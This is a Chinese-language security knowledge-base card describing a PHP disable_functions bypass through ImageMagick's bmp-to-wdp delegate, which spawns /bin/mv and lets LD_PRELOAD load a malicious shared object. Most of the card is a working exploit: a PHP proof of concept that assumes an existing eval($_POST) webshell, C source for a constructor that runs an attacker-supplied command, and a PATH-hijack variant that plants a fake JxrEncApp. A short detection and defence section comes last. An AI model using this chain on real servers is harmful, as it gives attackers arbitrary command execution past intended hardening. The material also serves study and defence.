---
id: web-php-rce-disable-functions-imagick-bmp-wdp-mv-delegate-ldpreload
title: PHP disable_functions 绕过：Imagick 将 bmp 转 wdp 时 delegate 调 /bin/mv 起子进程，putenv(LD_PRELOAD) 加载恶意 .so 执行命令
type: scenario
domain: web
path: web/php/rce
technique: imagick-bmp-wdp-mv-delegate-ldpreload-disable-functions
tags:
- php
- rce
- disable-functions
- imagick
- imagemagick
- delegate
- ld-preload
- putenv
- wdp
- bmp
- bypass
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-17'
updated: '2026-12-17'
verification:
  verified_by: V1343
  verified_at: '2026-12-17T03:11:51+08:00'
  notes: 已对照原文全文及图01-08核对：禁用函数列表、nginx/1.14.0、Linux 4.15.0-46-generic x86_64、imagick 3.4.3RC2 / ImageMagick 6.9.7-4 Q16 x86_64 20170114、policy.xml 禁 PS/EPI/PDF/XPS 与 URL/HTTPS/HTTP delegate、delegates.xml 的 bmp→wdp delegate（含 /bin/mv、JxrEncApp）均与原文一致；图05/06 的 ImagickException（InvokeDelegate/1867，实测环境报错中 mv 路径为 /usr/bin/mv，与 /bin/mv 在 Ubuntu 下同文件）与图07/08 的 putenv EVIL_CMDLINE+LD_PRELOAD 利用及 base64 中 + 需 URL 编码均与原文相符。dedup_review 成立：与 ept→gs 等既有 LD_PRELOAD 卡相比触发 delegate（bmp→wdp /bin/mv，writeImage 路径）与依赖（无需 gs）不同，属独立触发面。原文未写受影响版本，未设 affected_versions 正确。卡片无赛事名（原文标题含赛事与题名，未写入卡片）。
url: /docs/web/php/rce/web-php-rce-disable-functions-imagick-bmp-wdp-mv-delegate-ldpreload/
draft: false
kb_aliases:
- Imagick bmp wdp delegate
- JxrEncApp delegate
- ImageMagick /bin/mv delegate
- disable_functions Imagick LD_PRELOAD
- writeImage wdp 触发
- PATH 劫持 JxrEncApp
---

## 一句话结论

当 PHP 的 `disable_functions` 把 `system/exec/shell_exec/popen/proc_open/passthru/mail/ld` 等全禁、open_basedir 只放开 web 目录和 /tmp 时，只要装了 php-imagick，就可以用 `new Imagick($img); ->writeImage('x.wdp')` 触发 ImageMagick 的 `bmp→wdp` delegate——该 delegate 命令里带系统自带的 `/bin/mv`，即使 `JxrEncApp` 不存在也会先 fork/exec 出 `/bin/mv` 子进程；先 `putenv("LD_PRELOAD=/tmp/.../asd.so")`（并设 `EVIL_CMDLINE`），子进程加载恶意 .so 的 constructor 即可执行任意命令。

## 原理

- **disable_functions 只限制 PHP 层**：解析 `phpinfo()` 可见 `disable_functions` 禁掉全部执行命令函数和 `mail`、`ld`——这意味着常见的「`putenv(LD_PRELOAD)` + `mail()` 起 sendmail 子进程」路线被堵（mail 被禁），也堵掉了 ghostscript 0day 等已知路子（policy.xml 另禁了 PS/EPI/PDF/XPS coder 与 URL/HTTP delegate）。
- **ImageMagick delegate 会起外部进程**：ImageMagick 未实现所有格式的转换，`/etc/ImageMagick-6/delegates.xml` 为每种格式对定义了外部命令。默认配置里有：
  `<delegate decode="bmp" encode="wdp" command="/bin/mv &quot;%i&quot; &quot;%i.bmp&quot;; &quot;JxrEncApp&quot; -i &quot;%i.bmp&quot; -o &quot;%o.jxr&quot;; /bin/mv &quot;%i.bmp&quot; &quot;%i&quot;; /bin/mv &quot;%o.jxr&quot; &quot;%o&quot;"/>`
  把 bmp 编码成 wdp 时会 spawn 上面这条 shell 命令：`/bin/mv` 是系统自带绝对路径程序，先执行；`JxrEncApp` 一般没装，失败无妨；后续 mv 也在。
- **为什么这条链能绕**：起子进程这件事不依赖 policy 放行的 coder，也不依赖额外安装的 gs/ffmpeg；只要 `writeImage` 走到 bmp→wdp 的 delegate，`/bin/mv` 就会被 exec。用 strace 可看到即便 Imagick 抛 `Uncaught ImagickException: delegate failed ... error/delegate.c/InvokeDelegate/1867`（JxrEncApp 缺失），mv 进程已被拉起。
- **LD_PRELOAD 生效**：`putenv()` 未禁，改的是 PHP 进程环境；被 spawn 的 `/bin/mv` 继承环境，glibc 动态链接器按 `LD_PRELOAD` 先加载恶意 .so，`__attribute__((constructor))` 在 main 之前运行 → `system(getenv("EVIL_CMDLINE"))` 执行命令（用 EVIL_CMDLINE 传命令，避免 .so 里写死）。
- **环境特征**：Ubuntu 18.04 + nginx/1.14.0 + php-fpm + php-imagick（imagick 模块 3.4.3RC2，ImageMagick 6.9.7-4 Q16 x86_64 20170114），内核 4.15.0-46-generic x86_64；open_basedir 放了一个 /tmp/<32hex> 可写目录。

## 触发条件

- PHP 装有 imagick 扩展（ImageMagick 6 默认 delegates.xml 含 bmp→wdp 且命令带 `/bin/mv`）。
- 执行命令的函数与 `mail` 被 disable_functions 禁用，但 `putenv` 可用并可写文件到可写目录。
- policy.xml 未禁 bmp/wdp coder（默认只禁 PS/EPI/PDF/XPS）。
- 能通过 webshell 写 .so 与测试图片；目标为 glibc、x86_64，.so 与目标架构匹配。

## 利用步骤

1. `phpinfo()` 摸清 disable_functions 列表（system,exec,shell_exec,popen,proc_open,passthru,symlink,link,syslog,imap_open,ld,mail…）、imagick/ImageMagick 版本、open_basedir 及可写 /tmp 目录。
2. 写恶意 .so 到可写目录（如 `/tmp/<hash>/asd.so`）：constructor 里 `system(getenv("EVIL_CMDLINE"))`；用 PHP 的 base64_decode + file_put_contents 落盘（在 PHP 代码中 base64 里的 `+` 要 URL 编码，不然被当成空格）。
3. 写一张测试图片（可 base64 的 PNG：`iVBORw0KGgo...`）到同一目录。
4. `putenv("EVIL_CMDLINE=/readflag > /tmp/<hash>/flag.txt"); putenv("LD_PRELOAD=/tmp/<hash>/asd.so");`
5. `$i = new Imagick($data_file); $i->writeImage('/tmp/<hash>/qwe.wdp'); $i->clear();`
6. 触发 bmp→wdp delegate → `/bin/mv` 子进程加载 asd.so → 执行 EVIL_CMDLINE；`file_get_contents('flag.txt')` 拿回显。

## PoC

```php
// 假定已有 webshell：eval($_POST["backdoor"]);
putenv("EVIL_CMDLINE=/readflag > /tmp/xxx/flag.txt");
putenv("LD_PRELOAD=/tmp/xxx/asd.so");          // 预先写入的恶意 .so
$data_file = "/tmp/xxx/test.png";
$data = base64_decode("<PNG 的 base64，注意 + 需 URL 编码>");
file_put_contents($data_file, $data);
$thumb = new Imagick($data_file);
$thumb->writeImage("/tmp/xxx/qwe.wdp");        // 触发 bmp->wdp delegate -> /bin/mv
$thumb->clear();
echo file_get_contents("/tmp/xxx/flag.txt");
```

```c
// asd.so 核心（按目标架构编译）
#include <stdlib.h>
__attribute__((constructor)) void pwn(void) { system(getenv("EVIL_CMDLINE")); }
```

变体（PATH 劫持）：delegate 里的 `JxrEncApp` 是不带路径的命令名，走 PATH 查找：

```php
putenv("PATH=/tmp/xxx:" . getenv("PATH"));
file_put_contents("/tmp/xxx/JxrEncApp", "#!/bin/sh\n<要执行的命令>\n");
chmod("/tmp/xxx/JxrEncApp", 0755);
$thumb->writeImage("/tmp/xxx/qwe.wdp");        // delegate 找到 /tmp/xxx/JxrEncApp 并执行
```

## 变体与关联

- 变体：PATH 前置 + 同名 `JxrEncApp` 可执行文件；或 `putenv(MAGICK_CONFIGURE_PATH)` 放自定义 delegates.xml 改写 delegate 命令；同一思路可换成其它「命令里带绝对路径系统程序」的 delegate。
- 关联：[[web-php-rce-disable-functions-ld-preload]]、[[web-php-rce-disable-functions-imagick-ept-ghostscript-ldpreload-fflush]]、[[web-php-rce-disable-functions-imagick-ept-putenv-path-gs-hijack]]、[[web-php-rce-disable-functions-imagick-magick-configure-path-delegates-rce]]、[[web-php-rce-imagick-wmv-ffmpeg-delegate-ldpreload]]。
- 边界：需要 `putenv` 未禁（PHP 8 默认禁用 putenv）；目标须为 glibc；PHP-FPM 环境下环境变量传递依 `clear_env` 设置；若 policy.xml 把 bmp/wdp coder 也禁了，此路不通。

## 检测与防御

- 防护：`disable_functions` 之外把 `putenv` 一并禁用（PHP 8 默认）；不需要图片处理就禁 imagick 扩展；在 policy.xml 中把 BMP/WDP 等 coder 设为 rights=none，或删改带 `/bin/mv` 的 delegate；open_basedir 与可写目录收紧。
- 检测：php-fpm 进程树出现 `/bin/mv` 或 `/usr/bin/mv` 子进程、出现 `.wdp` 文件读写、`LD_PRELOAD` 环境变量、imagick 异常 `delegate failed ... JxrEncApp`。
- 内核侧：seccomp/AppArmor 限制 web 进程 fork/exec；限制 LD_PRELOAD（如 glibc 安全执行环境、环境变量白名单）。
